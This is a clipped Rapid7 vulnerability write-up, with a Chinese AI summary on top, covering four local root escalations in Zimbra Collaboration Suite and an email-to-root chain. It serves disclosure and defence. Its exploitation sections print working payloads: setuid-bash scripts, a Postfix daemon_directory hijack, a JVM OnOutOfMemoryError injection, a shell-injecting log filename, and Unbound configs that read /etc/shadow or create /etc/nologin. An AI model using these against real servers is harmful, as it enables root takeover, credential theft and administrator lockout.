---
title: Back Button
source: https://www.rapid7.com/blog/post/ve-zimbra-privilege-escalation-and-email-to-root-part-4
source_host: www.rapid7.com
clip_date: 2026-12-18T02:48:43+08:00
trace_id: 431ca61d-c0ec-40cb-ab0a-8d67906b3b95
content_hash: 4680c9eaffdd65e64795bf14b93c3015d8753f406a00f8777063a61b1a2f153c
status: synced
tags:
  - 邮件服务器安全
  - 本地提权
series: null
feed_source: Rapid7 Blog
ai_summary: Rapid7在Zimbra 10.1.23及更早版本发现4个本地提权漏洞，攻击者可从zimbra账户获得root权限，并可与XSS、文档服务RCE串联为“一封邮件到root”。
ai_summary_style: key-points
images_status:
  total: 5
  succeeded: 5
  failed_urls: []
notion_page_id: 43975244-d011-81d4-8da8-da0c3738fa09
ioc:
  cves:
    - CVE-2026-50056
    - CVE-2026-50057
    - CVE-2026-73571
    - CVE-2026-93640
    - CVE-2026-93643
    - CVE-2026-93645
    - CVE-2026-93647
  cwes: []
  hashes: []
  domains: []
  tools: []
  techniques: []
---

> 💡 **AI 总结（key-points）**
>
> Rapid7在Zimbra 10.1.23及更早版本发现4个本地提权漏洞，攻击者可从zimbra账户获得root权限，并可与XSS、文档服务RCE串联为“一封邮件到root”。
> 
> - **漏洞与修复状态：** 涉及Postfix管理、zmmailboxdmgr JVM参数注入、zmstat-fd日志轮转命令注入、zmunbound根文件访问；均为CVSS 7.8，前三者在10.1.23无公开修复，Unbound仅获不完整修复。
> - **核心利用方式：** 篡改Postfix的`daemon_directory`执行恶意`post-install`；用`-XX:OnOutOfMemoryError`与`-Xmx32m`在Jetty降权前触发命令；zmstat-fd将未加引号的日志名交给shell；zmunbound借`-c`和`include`读取`/etc/shadow`或创建`/etc/nologin`。
> - **完整攻击链：** 未认证发送COUNTER日历邮件，受害者在Classic中选中后触发XSS，继而调用文档服务RCE以zimbra执行代码，再经Postfix提权至root；受害者浏览器可代发请求并回传命令输出。
> - **影响与缓解：** root可控制邮件数据、服务凭据、私钥及软件；10.1.23仍可通过替换`unbound.conf`绕过`-c`封禁；限制相关sudo权限可阻断部分路径但可能影响运维，修复任一链环节即可断链。

## Overview

Rapid7 reported more than 80 vulnerabilities during its assessment of Zimbra Collaboration Suite (ZCS). [Part 1](https://www.rapid7.com/blog/post/ve-breaking-zimbra-identity-boundaries-part-1/) covered account compromise, email impersonation and unauthorized mailbox access, while [Part 2](https://www.rapid7.com/blog/post/ve-calendar-forgery-and-stored-xss-in-zimbra-part-2/) followed malicious email into the signed-in web client. [Part 3](https://www.rapid7.com/blog/post/ve-zimbra-document-service-ssrf-and-rce-part-3/) examined Zimbra's document services and reached command execution as the Unix account zimbra. This final post continues from that account to root through four local privilege-escalation flaws.

Zimbra runs its mail application and supporting services as zimbra, reserving root for selected maintenance tasks. That separation should limit the damage caused by an application compromise. Instead, the Postfix, mailbox-startup and statistics-log findings each provide arbitrary root command execution. The fourth flaw uses Zimbra's DNS-cache wrapper to read protected files and create or append to files as root. It does not directly provide a root shell, but it exposes secrets and can change host security controls, including denying new non-root SSH logins.

Cross-site scripting (XSS) in a signed-in Classic or Modern session, including the findings covered in [Part 2](https://www.rapid7.com/blog/post/ve-calendar-forgery-and-stored-xss-in-zimbra-part-2/), can be combined with either document-service remote code execution (RCE) flaw from [Part 3](https://www.rapid7.com/blog/post/ve-zimbra-document-service-ssrf-and-rce-part-3/) and an applicable local escalation. In one demonstration, an unauthenticated external attacker sends a single malicious calendar email. When the recipient selects it in Classic, its embedded browser payload crosses the document-service boundary and causes the mail server to execute an attacker-chosen command as root.

The attacker does not have to connect directly to Zimbra after delivering the message. The victim's signed-in browser and Zimbra's own services can complete the chain and relay the root command's output, so the exploit's web requests reach Zimbra from the victim's network.

We presented that chain at BruCON in [*Signed, Sealed, Compromised: Weaponizing Enterprise Mail Infrastructure*](https://youtu.be/NkM4UT2z0wc). The [live technical tracker](https://github.com/jburgess-r7/zimbra-vulnerability-tracker) contains the complete analyses, PoCs and attack chains, with patch information updated as fixes become available.

| **CVE** | **Finding** | **Rapid7 CVSS** | **Fixed release** |
| --- | --- | --- | --- |
| [CVE-2026-50057](https://nvd.nist.gov/vuln/detail/CVE-2026-50057) | Unrestricted Postfix administration | [7.8 High](https://www.first.org/cvss/calculator/3.1#CVSS:3.1/AV:L/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H) | No public fix as of 10.1.23 |
| [CVE-2026-50056](https://nvd.nist.gov/vuln/detail/CVE-2026-50056) | JVM argument injection in zmmailboxdmgr | [7.8 High](https://www.first.org/cvss/calculator/3.1#CVSS:3.1/AV:L/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H) | No public fix as of 10.1.23 |
| [CVE-2026-93645](https://nvd.nist.gov/vuln/detail/CVE-2026-93645) | Shell injection in statistics-log rotation | [7.8 High](https://www.first.org/cvss/calculator/3.1#CVSS:3.1/AV:L/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H) | No public fix as of 10.1.23 |
| [CVE-2026-93640](https://nvd.nist.gov/vuln/detail/CVE-2026-93640) | Root file access through zmunbound | [7.8 High](https://www.first.org/cvss/calculator/3.1#CVSS:3.1/AV:L/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H) | Incomplete fix in 10.1.23 |

## Product description

[Zimbra Collaboration Suite](https://www.zimbra.com/) is a self-hosted platform for email, calendars, contacts, tasks and file sharing. Its commercial server is sold as Network Edition, with Standard and Professional user licences. A deployment can combine the mailbox, directory, proxy and mail-transfer roles on one Linux server or distribute them across several systems.

Zimbra runs most application services under the Unix account zimbra, which also owns much of the application data and configuration. Selected maintenance programs run as root through [passwordless sudo commands](https://wiki.zimbra.com/wiki/Sudoers), allowing that account to manage services and file permissions without general administrative access to the host.

Postfix is Zimbra's mail transfer agent (MTA), responsible for receiving and routing email. The zmmailboxdmgr launcher starts the Java virtual machine that hosts the mailbox service and its Jetty web server. The zmstat-fd monitor gathers file-descriptor statistics, and installations with the optional DNS-cache role use the Unbound resolver through the zmunbound wrapper.

## Testing setup

We tested all four findings on ZCS 10.1.16, 10.1.21, 10.1.22 and 10.1.23 Network Edition running Ubuntu 22.04. The Unbound code and command examples use the original -c route, which worked through 10.1.22; its 10.1.23 behavior is covered in the Fix section.

The standalone PoCs require operating-system command execution as zimbra, obtainable through either document-service RCE flaw from [Part 3](https://www.rapid7.com/blog/post/ve-zimbra-document-service-ssrf-and-rce-part-3/). Postfix is included in a [standard single-server installation](https://zimbra.github.io/documentation/zimbra-10/single-server-install.html); in [multi-server deployments](https://zimbra.github.io/documentation/zimbra-10/multi-server-install.html), this escalation requires compromising the host running the MTA. The zmunbound route requires the optional DNS-cache package.

## Impact

Root execution gives the attacker control over the host's mail data, service credentials, private keys and software. They can alter future traffic or replace server components, extending a compromise beyond the mailbox or browser session that first exposed the server.

The Unbound flaw exposes root-readable secrets through configuration-parser errors and permits root-owned file creation or log appending at a chosen path. Creating /etc/nologin through this flaw immediately prevented new non-root SSH sessions on the tested Ubuntu host.

## Unrestricted Postfix administration (CVE-2026-50057)

Zimbra's MTA package lets the zimbra account run [Postfix administration commands](https://github.com/jburgess-r7/zimbra-vulnerability-tracker/blob/main/vulnerabilities/CVE-2026-50057.md) as root. The arguments are unrestricted, allowing the caller to change where Postfix loads its maintenance programs and then ask it to execute one.

### Technical analysis

#### Configuration selects the root maintenance program

Postfix separates configuration changes from service administration. postconf reads or edits its configuration, while postfix performs administrative actions such as starting the MTA and repairing file permissions. Zimbra's MTA installation gives the service account passwordless root access to both programs:

```bash
(root) NOPASSWD: /opt/zimbra/common/sbin/postconf # [0] unrestricted configuration edits
(root) NOPASSWD: /opt/zimbra/common/sbin/postfix  # [1] unrestricted options and actions
```

Neither sudo entry restricts the arguments. At \[0\], zimbra can therefore use postconf -e to change any supported parameter in /opt/zimbra/common/conf/main.cf, including settings that select executable paths. At \[1\], it can invoke every Postfix administrative action as root using that configuration.

The daemon_directory parameter tells Postfix where to find its daemon and maintenance programs, normally /opt/zimbra/common/libexec. When the root postfix control process starts, it reads this value from main.cf and exports it to the environment. The single-instance branch in the [Postfix control program](https://github.com/vdukhovni/postfix/blob/v3.6.14/postfix/src/postfix/postfix.c#L636-L644) then builds the script path and dispatches the requested action:

```c
// postfix.c: inside the single-instance branch
script = concatenate(var_daemon_dir, "/postfix-script", (char *) 0); // [2] build path from daemon_directory
// ... optind sanity check omitted ...
argv[optind - 1] = script;
execvp(script, argv + optind - 1); // [3] execute the configured script
```

The path at \[2\] uses the configured directory, and the script executed at \[3\] inherits root. For set-permissions, the stock script delegates to another program in that directory:

```bash
set-permissions|upgrade-configuration)
    $daemon_directory/post-install create-missing "$@" # [4] inherits root
    ;;
```

This action normally repairs ownership and permissions in the installed Postfix tree. However, the path at \[4\] comes from a setting that zimbra can change through \[0\]. If daemon_directory points to a service-account-owned directory, the root administration process executes programs controlled by that account.

The installed /opt/zimbra/common/conf directory is also group-writable by zimbra, allowing replacement of the normal main.cf without the root postconf command. Restricting postconf alone would therefore leave the executable-path setting under the service account's control.

The configuration change takes effect on the next administrative invocation, which reads main.cf independently of the running MTA. There is no need to restart or reload Postfix before the replacement program executes.

#### Alternate configurations reach the same root execution path

The installed configuration need not be modified at all. The postfix -c option loads a caller-selected main.cf; setting daemon_directory there makes the root process at \[3\] execute a postfix-script from a directory controlled by zimbra. Since the requested action is passed to that script as an argument, even status is enough to run the payload.

### Exploitation

From a zimbra shell, the attacker creates a replacement daemon directory and links the installed programs into it. These symlinks preserve the legitimate postfix-script and satisfy its checks for programs such as master; only post-install is replaced with the payload:

```bash
POSTCONF=/opt/zimbra/common/sbin/postconf
POSTFIX=/opt/zimbra/common/sbin/postfix
ORIG_DD=$(sudo "$POSTCONF" -h daemon_directory)
EVIL_DIR=$(mktemp -d /opt/zimbra/data/tmp/.postfix-lpe.XXXXXX)
for program in "$ORIG_DD"/*; do
    name=$(basename "$program")
    [ "$name" != "post-install" ] && ln -s "$program" "$EVIL_DIR/$name"
done
cat > "$EVIL_DIR/post-install" <<'EOF' # [5] replacement maintenance script
#!/bin/sh
cp /bin/bash /tmp/rootbash
chown root:root /tmp/rootbash
chmod 4755 /tmp/rootbash
EOF
chmod 755 "$EVIL_DIR/post-install"
```

The script created at \[5\] is the post-install that the stock dispatcher calls at \[4\]. Once invoked as root, it creates a root-owned copy of Bash with the setuid bit. The attacker selects this directory, triggers the call and restores the original configuration:

```bash
sudo "$POSTCONF" -e "daemon_directory=$EVIL_DIR" # [6] select the attacker-owned directory
sudo "$POSTFIX" set-permissions                  # [7] execute its post-install as root
sudo "$POSTCONF" -e "daemon_directory=$ORIG_DD"  # [8] restore the installed directory
rm -rf "$EVIL_DIR"
```

The change at \[6\] supplies the directory used to build the script path at \[2\]. The call at \[7\] loads the legitimate dispatcher through its symlink, then reaches \[4\] with the attacker's post-install in place. Restoring the configuration at \[8\] leaves the setuid shell available without restarting the MTA.

*Figure 1: Postfix dispatch through the attacker-controlled daemon directory.*

![part-4-figure-01-postfix-dispatch.png](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/ec3f7bbe98e8ae74.png)

The [Postfix PoC](https://github.com/jburgess-r7/zimbra-vulnerability-tracker/blob/main/pocs/CVE-2026-50057/postfix_sudo_lpe.py) automates this sequence:

```bash
$ python3 pocs/CVE-2026-50057/postfix_sudo_lpe.py --exploit
[+] sudo permits postconf -e with an arbitrary value
[+] sudo permits postfix set-permissions
[+] Current daemon_directory: /opt/zimbra/common/libexec
[*] Redirecting daemon_directory to /opt/zimbra/data/tmp/.postfix-lpe-hl3sfen7
[*] Running postfix set-permissions
[*] Restoring daemon_directory to /opt/zimbra/common/libexec
[+] Attacker-selected post-install executed as root
uid=999(zimbra) gid=999(zimbra) euid=0(root) groups=999(zimbra),5(tty),998(postfix)
[+] Root shell: /tmp/rootbash -p
[+] Remove it with --cleanup when finished
```

The output retains uid=999(zimbra) because that is the account that launched the shell, while euid=0(root) shows that the shell has root privileges. Bash's -p option preserves those privileges when running a command through the shell:

```bash
$ /tmp/rootbash -p -c whoami
root
```

The PoC's --cleanup option removes the root shell after use.

### Impact

An attacker executing as zimbra on an affected MTA host gains unrestricted root command execution. On a single-server installation, this reaches the same host that stores users' mailboxes. On a separate MTA node, it gives control over the mail-transfer host and the traffic and secrets available there.

## JVM argument injection in the mailbox launcher (CVE-2026-50056)

The [mailbox launcher](https://github.com/jburgess-r7/zimbra-vulnerability-tracker/blob/main/vulnerabilities/CVE-2026-50056.md), zmmailboxdmgr, starts the Java virtual machine (JVM) that hosts Zimbra's mailbox services. It initially runs as root so the Jetty web server can perform privileged setup, then drops to zimbra. Caller-supplied JVM options let an attacker postpone that drop and execute a command before it happens.

### Technical analysis

#### The launcher accepts unlisted JVM options

The sudo policy permits /opt/zimbra/libexec/zmmailboxdmgr without restricting arguments. Its start operation accepts JVM options from the caller, checks each one with IsAllowedJVMArg() and adds accepted options to the argument vector passed to /opt/zimbra/common/bin/java. The launcher executes Java as root; the later Jetty startup is responsible for changing the process's user and group to zimbra.

The filter rejects options matching one of 21 forbidden prefixes. Its decompiled loop is shown below with the recovered symbol names retained. arg1 is the supplied option, and obj.DisallowedJVMArgs is the prefix array:

```c
// IsAllowedJVMArg(): decompiled loop and return
i = 0;
while( true ) {
    if (0x14 < i) {
        return 1; // [0] accept after all 21 prefixes miss
    }
    n = sym.imp.strlen(*(obj.DisallowedJVMArgs + i * 8));
    iVar1 = sym.imp.strncmp(arg1,*(obj.DisallowedJVMArgs + i * 8),n);
    if (iVar1 == 0) break; // [1] a forbidden prefix matched
    i = i + 1;
}
return 0; // [2] reject the matching option
```

strncmp() checks whether the supplied option starts with the current forbidden prefix. A match at \[1\] leads to rejection at \[2\]; if none of the prefixes match, \[0\] accepts the option and the caller passes it to Java. The blocked prefixes cover classpath changes, agent loading and module-system options, but contain no -XX: entry.

Java's -XX:OnOutOfMemoryError option lets the caller supply an operating-system command to run if the JVM exhausts its heap. Since zmmailboxdmgr starts Java as root, the attacker needs that command to run before Jetty drops privileges.

#### A permitted property delays Jetty's privilege drop

The attacker can delay that drop with -Djetty.startServerAsPrivileged=true, which also passes the blocklist. At startup, Jetty copies the JVM's system properties into its XML property map. The installed configuration reads jetty.startServerAsPrivileged from that map:

```xml
<New class="org.eclipse.jetty.setuid.SetUIDListener">
  <Set name="startServerAsPrivileged">
    <Property name="jetty.startServerAsPrivileged" default="false"/> <!-- [3] early privilege drop by default -->
  </Set>
  <!-- ... umask setting omitted ... -->
  <Set name="username">zimbra</Set>
  <Set name="groupname">zimbra</Set>
  <!-- ... file-descriptor resource-limit configuration omitted ... -->
</New>
```

At \[3\], the property defaults to false; the accepted -D option overrides it with true. Jetty handles this setting in two lifecycle callbacks, shown in the following excerpts decompiled with CFR from the packaged jetty-setuid-java-1.0.4 class:

```java
public void lifeCycleStarting(LifeCycle lifecycle) {
    // ... environment warning, umask and resource-limit setup omitted ...
    if (this._startServerAsPrivileged) {
        return; // [4] skip the early privilege drop
    }
    // ... thread-pool/connector startup and its exception handling omitted ...
    this.setGidUid(); // [5] default privilege drop
}
```

With the default false value, lifeCycleStarting() reaches setGidUid() at \[5\] before the web applications load. Setting the property to true instead makes the callback return at \[4\] with the JVM still root. The other callback performs the deferred drop after startup completes:

```java
public void lifeCycleStarted(LifeCycle server) {
    if (this._startServerAsPrivileged) {
        this.setGidUid(); // [6] deferred privilege drop
    }
}
```

The JVM therefore remains root throughout web application loading, with the privilege drop at \[6\] deferred until startup succeeds.

#### Forcing an out-of-memory error during startup

The blocklist also permits -Xmx, which sets the maximum Java heap size. Supplying -Xmx32m leaves 32 MB for mailbox startup, causing the JVM to exhaust its heap while Jetty loads the web applications. This triggers the OnOutOfMemoryError command while Java is still root; startup fails before lifeCycleStarted() can reach the deferred drop at \[6\].

*Figure 2: Mailbox startup with and without the injected JVM options.*

![part-4-figure-02-mailbox-startup.png](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/55705787ba2400bb.png)

### Exploitation

The attacker first writes /tmp/pwn.sh, the script that the JVM's out-of-memory handler will execute:

```bash
cat > /tmp/pwn.sh <<'EOF' # [7] command for the JVM's OOM callback
#!/bin/sh
cp /bin/bash /tmp/rootbash
chown root:root /tmp/rootbash
chmod 4755 /tmp/rootbash
EOF
chmod 700 /tmp/pwn.sh
```

After stopping the existing mailbox JVM, the attacker starts it with three options that pass the argument filter:

```bash
sudo /opt/zimbra/libexec/zmmailboxdmgr start \
  -Djetty.startServerAsPrivileged=true \
  '-XX:OnOutOfMemoryError=/tmp/pwn.sh' \
  -Xmx32m # [8] exhaust the heap during privileged startup
```

With the startup property selecting the early return at \[4\], the heap limit at \[8\] triggers the handler before the deferred drop at \[6\]. The script at \[7\] therefore creates a root-owned, setuid /tmp/rootbash.

The [mailbox-launcher PoC](https://github.com/jburgess-r7/zimbra-vulnerability-tracker/blob/main/pocs/CVE-2026-50056/zmmailboxdmgr_jvm_lpe.py) automates this sequence. Selected output from a successful run follows:

```bash
$ python3 pocs/CVE-2026-50056/zmmailboxdmgr_jvm_lpe.py --exploit
[*] Stopping mailboxd
[*] Starting the mailbox JVM with the OOM handler
[+] Root shell created after 7s
uid=999(zimbra) gid=999(zimbra) euid=0(root) groups=999(zimbra),5(tty),998(postfix)
[*] Starting mailboxd with its normal configuration
[+] Mailboxd restarted normally
[+] Root access: /tmp/rootbash -p
[+] Remove the artifact with --cleanup when finished
```

Once mailboxd is running normally, the attacker can open /tmp/rootbash -p. The --cleanup option removes the shell and launcher output.

Unlike the Postfix route, this operation interrupts mailboxd while the malicious startup runs and the normal service restarts. Webmail and other mailbox services are unavailable during that interval.

### Impact

The callback provides unrestricted root execution on the mailbox host. This includes access to the operating system and secrets that ordinary zimbra processes cannot read, as well as the ability to replace privileged services or install persistence outside the mail application.

## Shell injection in statistics-log rotation (CVE-2026-93645)

The [statistics monitor](https://github.com/jburgess-r7/zimbra-vulnerability-tracker/blob/main/vulnerabilities/CVE-2026-93645.md), zmstat-fd, gathers file-descriptor statistics as root. Its sudo rule allows arbitrary arguments, including a caller-selected log path. The rotation code interpolates that path into a shell command, so shell metacharacters in a filename execute as root.

### Technical analysis

#### A writable log path becomes a root shell command

The installed rule permits every argument to the monitor:

```bash
%zimbra ALL=NOPASSWD:/opt/zimbra/libexec/zmstat-fd *
```

The driver resolves the existing file specified by --log with realpath() and checks whether its path starts with an allowed prefix, such as /opt/zimbra/data/tmp or /tmp. It does not reject semicolons in the filename, so /opt/zimbra/data/tmp/log;id;.csv passes the check.

The monitor opens the selected log before entering its statistics loop. If the file already exists, openLogFile() scans it for a date and decides whether to rotate it. The relevant excerpts below come from Zimbra::Mon::Zmstat:

```bash
# openLogFile(): inside the existing-file branch
my $stale = 0;
my $date = "";
my $today = getDate();
# ... reading the existing file for a statistics date omitted ...
$stale = 1 if $date ne $today; # [0] an empty file is stale
if ($stale) {
    print STDERR "$logfile was stale ($date) pre-rotating\n";
    return rotateLogFile($fh, $logfile, $heading, $date); # [1] rotate the stale log
}
```

With an empty file, $date stays empty and the comparison at \[0\] marks it stale. The call at \[1\] therefore reaches rotation before any statistics are collected. rotateLogFile() uses that empty date when constructing the paths for its shell commands:

```bash
# rotateLogFile()
my ($name, $path) = File::Basename::fileparse($logfile);
# ... undefined-date fallback omitted; the supplied empty string is defined ...
my $rotatedir = "$path/$date";
# ... directory creation, ownership and filehandle close omitted ...
my $rotatefile = "$rotatedir/$name";
my $rotateGz = "$rotatefile.gz";
# ... previous-gzip handling omitted ...
if (! -e $rotatefile) {
    my $rc = system("cat $logfile | gzip -c > $rotateGz"); # [2] unquoted paths passed to shell
    # ... return-code handling and source-file removal omitted ...
} else {
    my $rc = system("cat $rotatefile $logfile | gzip -c > $rotateGz"); # [3] concatenate branch also invokes shell
    # ... return-code handling and source-file removal omitted ...
}
```

For the empty file, $rotatefile resolves to the same existing path as $logfile, selecting \[3\]. Both \[2\] and \[3\] contain a pipe and redirection, causing Perl to invoke a shell. Neither quotes the filenames, so shell metacharacters in the chosen log path can execute commands with the monitor's root privileges.

#### Reaching rotation while the monitor is running

The monitor records its process ID (PID) in a file so that subsequent invocations can detect it. When createPidFile() finds the existing root process, it exits before log rotation. However, the monitor's stop action lets zimbra remove that record without stopping the process:

```bash
if (@ARGV > 0 && $ARGV[0] eq 'stop') { # [4] runs before the normal UID check
    my $dir = getPidFileDir();
    my $pidFile = "$dir/zmstat-fd-real.pid";
    my $pid = readPidFile($pidFile);
    if (!kill(0, $pid)) { # [5] permission failure also returns false
        unlink($pidFile); # [6] remove the PID file
    } elsif (kill(15, $pid) == 1) {  # SIGTERM
        unlink($pidFile);
    } elsif (kill(9, $pid) == 1) {
        unlink($pidFile);
    }
    exit;
}
```

The attacker invokes the stop action at \[4\] as zimbra. The kill(0, $pid) call at \[5\] checks for the process without sending a signal, but it still requires permission to signal that process. Because zimbra lacks that permission for the root monitor, the check fails with EPERM. The code mistakes this for a dead process and deletes its PID file at \[6\]. The containing directory belongs to zimbra, allowing the deletion while the root monitor continues running.

A second invocation through sudo can now reach the injected log path. The injected root script can restore the original PID entry before running the requested command.

### Exploitation

The exploit places an empty log and three scripts in a temporary directory beneath /opt/zimbra/data/tmp. The chosen command goes in command.sh, and run.sh calls restore.sh to restore the monitor's PID file before executing command.sh. From that directory, the following commands put sh run.sh in the log filename and pass that filename to the monitor:

```bash
LOGFILE='stale;sh run.sh>result.bin 2>&1;exit 97;.csv'
: > "$LOGFILE" # [7] empty log selects stale-file rotatio
/opt/zimbra/libexec/zmstat-fd stop # [8] remove the live monitor's PID entry
sudo -n /opt/zimbra/libexec/zmstat-fd --log "$PWD/$LOGFILE" --interval 1 # [9] deliver the malicious filename
```

The empty file at \[7\] reaches the stale-log path at \[0\] and \[1\]. The unprivileged call at \[8\] takes the stop branch at \[4\], removing the PID entry so \[9\] can reach rotation.

The quoted --log value reaches the monitor as one pathname. When the rotation code inserts it unquoted into the command at \[3\], the root shell interprets the semicolons as command separators:

*Figure 3: Shell interpretation of the injected log filename.*

![part-4-figure-03-log-filename-injection.png](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/ee771f3bd7431801.png)

For the id example below, command.sh runs id. The relevant lines of run.sh show the PID restoration followed by command execution, with output framing and exit-status reporting omitted:

```bash
#!/bin/sh
set -u
sh restore.sh || exit 90 # [10] restore the original monitor PID as root
# ... command-output framing omitted ...
(
  /usr/bin/timeout -k 2 30 /bin/sh command.sh # [11] execute the selected command
) 2>&1
# ... exit-status capture and command-output framing omitted ...
exit 0
```

Restoring the PID file at \[10\] lets service-management commands continue to find the original monitor while \[11\] executes the attacker's command as root.

The [statistics-monitor PoC](https://github.com/jburgess-r7/zimbra-vulnerability-tracker/blob/main/pocs/CVE-2026-93645/zmstat_fd_root.py) prepares the files, restores the PID entry and collects the command output:

```bash
$ python3 pocs/CVE-2026-93645/zmstat_fd_root.py --command id
[*] removing the PID gate without stopping the monitor
[*] executing the command through root log rotation
uid=0(root) gid=0(root) groups=0(root)
[+] command completed as root (exit 0); vulnerable zmstat-fd exited with status 2; the monitor remained running
```

The injected command succeeds before exit 97 terminates the rotation shell. The new monitor invocation consequently reports a rotation failure and exits with status 2, while the original wrapper and root monitor retain their PIDs. The PoC removes its temporary files after collecting the output, without restarting the statistics service.

### Impact

The attacker obtains arbitrary root command execution without interrupting the running monitor.

## Root file access through the DNS-cache wrapper (CVE-2026-93640)

Zimbra's optional DNS cache uses the Unbound resolver. Its [zmunbound wrapper](https://github.com/jburgess-r7/zimbra-vulnerability-tracker/blob/main/vulnerabilities/CVE-2026-93640.md) is permitted through sudo without argument restrictions, letting zimbra select the configuration that a root Unbound process loads.

### Technical analysis

#### Configuration parsing exposes root-readable files

The effective sudo permission is:

```bash
(root) NOPASSWD: /opt/zimbra/libexec/zmunbound
```

The wrapper passes its arguments directly to Unbound:

```bash
export LD_PRELOAD=/opt/zimbra/common/lib/libtcmalloc_minimal.so
exec /opt/zimbra/common/sbin/unbound "$@" # [0] includes a caller-selected -c
```

At \[0\], the attacker can supply -c with a configuration they control. The wrapper does not bind the root invocation to Zimbra's installed DNS configuration or restrict the directives it can contain. Unbound reads and parses the selected file as root, before applying its configured user change or filesystem jail.

Unbound's [include directive](https://unbound.docs.nlnetlabs.nl/en/latest/manpages/unbound.conf.html#including-files) opens the named file with the parser's root privileges. When the file contains text that Unbound does not recognize as configuration, the parser copies those tokens and their line numbers into errors on stderr. The zimbra caller receives that output even though it cannot open the file directly. Unbound exits after the parsing failure, so the disclosure occurs before the DNS service starts.

#### Root-owned file creation and appending

The configuration also controls where Unbound writes its logs. Setting username and chroot to empty strings keeps the process running as root with access to the host filesystem, allowing it to create or append to the file named by logfile. The attacker chooses the destination, while the written content follows Unbound's log format.

An attacker can use this to create /etc/nologin, which Ubuntu's standard SSH login checks treat as an instruction to deny new non-root logins. The restriction takes effect without a service restart, while existing sessions and root access remain available.

### Exploitation

#### Reading /etc/shadow

The attacker writes a configuration that includes /etc/shadow, then passes it to the privileged wrapper:

```bash
cat > /tmp/read.conf <<'EOF'
server:
    interface: 127.0.0.1
    port: 1
    username: ""
    chroot: ""
    do-daemonize: no
include: "/etc/shadow" # [1] parse the protected file as configuration
EOF
sudo /opt/zimbra/libexec/zmunbound -c /tmp/read.conf 2>&1 # [2] select the attacker's configuration
```

The -c argument at \[2\] passes through the wrapper's "$@" at \[0\]. Root Unbound then follows the include at \[1\], reporting shadow-file fields to the unprivileged caller. The [Unbound PoC](https://github.com/jburgess-r7/zimbra-vulnerability-tracker/blob/main/pocs/CVE-2026-93640/zmunbound_file_access.py) groups these tokens by line number and rejoins shadow-file fields with colons:

```bash
$ python3 pocs/CVE-2026-93640/zmunbound_file_access.py --read /etc/shadow --output recovered-shadow --raw-errors
[+] sudo permits zmunbound -c with an attacker-selected file
[+] /opt/zimbra/libexec/zmunbound passes all arguments to /opt/zimbra/common/sbin/unbound
[*] Asking root Unbound to include /etc/shadow
[+] Root opened /etc/shadow; reconstructed 51 line(s)
[+] Wrote reconstructed content to recovered-shadow
--- raw Unbound parser output ---
...
/etc/shadow:48: error: unknown keyword 'researcher'
/etc/shadow:48: error: unknown keyword '$y$j9T$/bH.Rh3UV6U/ZOrYOx4JR.$mCCvaUhBdzuxmLC69VdjHOKq5BOvCHXx7NcC31wrC6D'
/etc/shadow:48: error: unknown keyword '20760'
/etc/shadow:48: error: unknown keyword '0'
/etc/shadow:48: error: unknown keyword '99999'
...
```

The excerpt shows the researcher account's username, password hash and password-age fields. Other parser errors are omitted. Reconstruction depends on the target's syntax: whitespace, comments and valid Unbound directives can affect what survives the parser, so it does not return every file byte unchanged.

#### Creating /etc/nologin

For its --append /etc/nologin mode, the PoC selects a logfile in a valid configuration. The relevant fields are:

```bash
server:
    logfile: "/etc/nologin" # [3] create a file checked by SSH's login policy
    # ... PID file, loopback listener and port omitted ...
    username: ""
    chroot: ""
    # ... daemonization, verbosity and control-listener settings omitted ...
```

Running the PoC with these settings creates the /etc/nologin file selected at \[3\] and writes Unbound log data into it:

```bash
$ python3 pocs/CVE-2026-93640/zmunbound_file_access.py --append /etc/nologin
[+] sudo permits zmunbound -c with an attacker-selected file
[+] /opt/zimbra/libexec/zmunbound passes all arguments to /opt/zimbra/common/sbin/unbound
[*] Starting root Unbound with logfile /etc/nologin
[+] Root Unbound opened the selected logfile
[+] Confirmed root creation or append at /etc/nologin
```

The PoC stops its temporary Unbound process afterward, but /etc/nologin remains. In the test, the stock SSH PAM control denied a new non-root login until an existing root-capable session removed that file, restoring login immediately.

### Impact

The file operations extend access beyond mail data to host secrets and login controls. Recovered password hashes can be attacked offline, while denying new SSH sessions can obstruct administrators responding to an intrusion.

### Fix

[ZCS 10.1.23](https://wiki.zimbra.com/wiki/Zimbra_Releases/10.1.23) blocks the -c option, but root still loads /opt/zimbra/conf/unbound.conf. Although the file was mode 0440, zimbra owned its parent directory and could replace it on our upgraded server. We used that route to recover the research account's password hash from /etc/shadow and create /etc/nologin, blocking new non-root SSH logins. A complete fix must also protect the configuration from replacement. The [tracker](https://github.com/jburgess-r7/zimbra-vulnerability-tracker/blob/main/vulnerabilities/CVE-2026-93640.md#patch-analysis) contains the patch diff and reproduction details.

## From one email to root

An XSS payload in a signed-in Classic or Modern session can invoke either document-service RCE from [Part 3](https://www.rapid7.com/blog/post/ve-zimbra-document-service-ssrf-and-rce-part-3/), then use an applicable local escalation to reach root.

The demonstration below uses COUNTER, DownloadAs and Postfix. It requires Briefcase and Document Editing to be enabled, with the affected x86-64 OnlyOffice converter and Postfix installed on the same host.

*Figure 4: One demonstrated combination of browser XSS, document-service RCE and local privilege escalation.*

![part-4-figure-04-email-to-root.png](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/0365be2ecc69ee4b.png)

1.  **Email to browser (**[**CVE-2026-93647**](https://github.com/jburgess-r7/zimbra-vulnerability-tracker/blob/main/vulnerabilities/CVE-2026-93647.md)**).** An unauthenticated sender delivers a meeting counter-proposal (COUNTER) with a fresh meeting identifier. Selecting it in the Inbox triggers the [Part 2 sender-address XSS](https://www.rapid7.com/blog/post/ve-calendar-forgery-and-stored-xss-in-zimbra-part-2/): a short loader in From reads and executes the larger script in the email body. This loader relies on the browser-frame order used when Classic displays the message preview to the right of the message list.
    
